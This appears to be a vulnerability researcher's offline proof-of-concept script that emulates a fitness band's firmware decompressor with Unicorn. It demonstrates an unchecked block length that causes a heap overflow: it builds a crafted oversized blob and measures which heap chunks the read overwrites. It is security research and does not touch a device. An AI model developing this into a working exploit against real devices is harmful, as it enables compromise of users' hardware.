#!/usr/bin/env python3
"""Offline proof: unchecked block length in the `0x82` resource decompressor.

The DFU firmware module (`type 0x00`) needs a valid `HMFWSIGN`.  The
compressed-resource module (`type 0x82`) is validated with a plain CRC, and
its finish callback (`0x545b8`) streams the staged blob through `0x54d40`.

`0x54d40` allocates a 0x1400-byte input buffer, reads a 9-byte block header,
takes the 32-bit field at header+1 as a read length and passes it straight to
`0x52708` without comparing it with 0x1400.  A block length above 0x1400
therefore reads attacker-controlled bytes past the heap buffer.

This script calls `0x54d40` from the stock `1.0.6.20` payload under Unicorn
with a fake block-read callback and reports the read destination and length,
plus the heap chunks that the read overwrites.  Nothing talks to the band.

Usage:
    python3 poc.py [payload.bin] [block_len]
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_CODE
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_R4,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../2026-11-29-offline-emulation")
from probe import Machine, SRAM_TOP  # noqa: E402

MALLOC = 0xDF14C
MALLOC_RETURN = 0xDF22A
FREE = 0xDF258
RTOS_NOTIFY = 0xDE098
READ_TRAMPOLINE = 0xE7ABC   # handle->vtable[+8]
WRITE_TRAMPOLINE = 0xE7AD6  # handle->vtable[+0xc]
DECOMPRESS = 0x54D40
TRAP = 0x0FF0_0000

INPUT_BUFFER = 0x1400
OUTPUT_BUFFER = 0x1000


def build_blob(block_len: int, uncompressed: int = OUTPUT_BUFFER) -> bytes:
    header = b"\x00" + struct.pack("<II", block_len, uncompressed)
    body = bytes((i * 37 + 11) & 0xFF for i in range(block_len))
    blob = header + body
    if len(blob) < block_len:
        blob += bytes(block_len - len(blob))
    return blob[:block_len]


def main(argv: list[str]) -> int:
    path = argv[1] if len(argv) > 1 else "/tmp/opencode/payload.bin"
    block_len = int(argv[2], 0) if len(argv) > 2 else 0x4000
    payload = open(path, "rb").read()
    blob = build_blob(block_len)

    m = Machine(payload)
    uc = m.uc
    allocations: list[tuple[int, int]] = []   # (requested size, pointer)
    reads: list[tuple[int, int, int]] = []     # (buffer, offset, length)
    writes: list[tuple[int, int, int]] = []    # (offset, length, buffer)
    want = {"size": 0}
    skip_free = {"count": 0}

    def hook(uc, address, _size, _user):
        if address == MALLOC:
            want["size"] = uc.reg_read(UC_ARM_REG_R0)
        elif address == MALLOC_RETURN:
            allocations.append((want["size"], uc.reg_read(UC_ARM_REG_R4)))
        elif address in (FREE, RTOS_NOTIFY):
            if address == FREE:
                skip_free["count"] += 1
            # The allocator posts an RTOS semaphore; that path needs the
            # kernel and is irrelevant to the parser being measured.
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == READ_TRAMPOLINE:
            offset = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            chunk = blob[offset:offset + length]
            uc.mem_write(buf, chunk + bytes(length - len(chunk)))
            reads.append((buf, offset, length))
            uc.reg_write(UC_ARM_REG_R0, length)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == WRITE_TRAMPOLINE:
            offset = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            writes.append((offset, length, buf))
            uc.reg_write(UC_ARM_REG_R0, length)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    uc.hook_add(UC_HOOK_CODE, hook, begin=MALLOC, end=MALLOC)
    uc.hook_add(UC_HOOK_CODE, hook, begin=MALLOC_RETURN, end=MALLOC_RETURN)
    uc.hook_add(UC_HOOK_CODE, hook, begin=FREE, end=FREE)
    uc.hook_add(UC_HOOK_CODE, hook, begin=RTOS_NOTIFY, end=RTOS_NOTIFY)
    uc.hook_add(UC_HOOK_CODE, hook, begin=READ_TRAMPOLINE, end=READ_TRAMPOLINE)
    uc.hook_add(UC_HOOK_CODE, hook, begin=WRITE_TRAMPOLINE, end=WRITE_TRAMPOLINE)

    # 0x54d40(handle, offset, size, target, out1, out2); the prologue consumes
    # 0x58 bytes, so args 5 and 6 are read at [caller_sp] and [caller_sp+4].
    sp = SRAM_TOP - 0x20
    uc.reg_write(UC_ARM_REG_SP, sp)
    uc.mem_write(sp, (0).to_bytes(4, "little"))
    uc.mem_write(sp + 4, (0).to_bytes(4, "little"))
    uc.reg_write(UC_ARM_REG_R0, 0x1111)
    uc.reg_write(UC_ARM_REG_R1, 0)
    uc.reg_write(UC_ARM_REG_R2, len(blob))
    uc.reg_write(UC_ARM_REG_R3, 0x2222)
    uc.reg_write(UC_ARM_REG_LR, TRAP | 1)

    error = None
    try:
        uc.emu_start(DECOMPRESS | 1, 0, count=4_000_000)
    except Exception as exc:  # noqa: BLE001
        error = exc

    status = uc.reg_read(UC_ARM_REG_R0)
    print(f"payload: {path}")
    print(f"block length field: 0x{block_len:x}, blob: {len(blob)} bytes")
    print(f"return: 0x{status:08x}" + (f" ({error})" if error else ""))
    for size, ptr in allocations:
        print(f"malloc 0x{size:04x} -> 0x{ptr:08x}")
    for buf, offset, length in reads:
        print(f"read  dst=0x{buf:08x} off=0x{offset:x} len=0x{length:x}")
    for offset, length, buf in writes:
        print(f"write off=0x{offset:x} len=0x{length:x} src=0x{buf:08x}")
    if skip_free["count"]:
        print(f"free calls skipped: {skip_free['count']}")

    # Measure the overflow using the first allocation (the 0x1400 buffer).
    if allocations:
        size, ptr = allocations[0]
        for read_ptr, _off, read_len in reads:
            if read_ptr != ptr or read_len <= size:
                continue
            over = read_len - size
            print(f"OVERFLOW: read of 0x{read_len:x} into 0x{size:x}-byte "
                  f"buffer at 0x{ptr:08x} (+0x{over:x})")
            for other_size, other_ptr in allocations[1:]:
                rel = other_ptr - ptr
                tag = "inside overflow" if 0 <= rel < read_len else "outside"
                print(f"  later malloc 0x{other_size:04x} at 0x{other_ptr:08x} "
                      f"(+0x{rel:x}, {tag})")
            tail = ptr + size
            got = bytes(uc.mem_read(tail, min(32, over)))
            print(f"  bytes at buffer end: {got.hex()}")
            expected = blob[size:size + len(got)]
            print(f"  expected there:     {expected.hex()} "
                  f"({'match' if got == expected else 'differs'})")
            return 0
    print("no overflow measured")
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
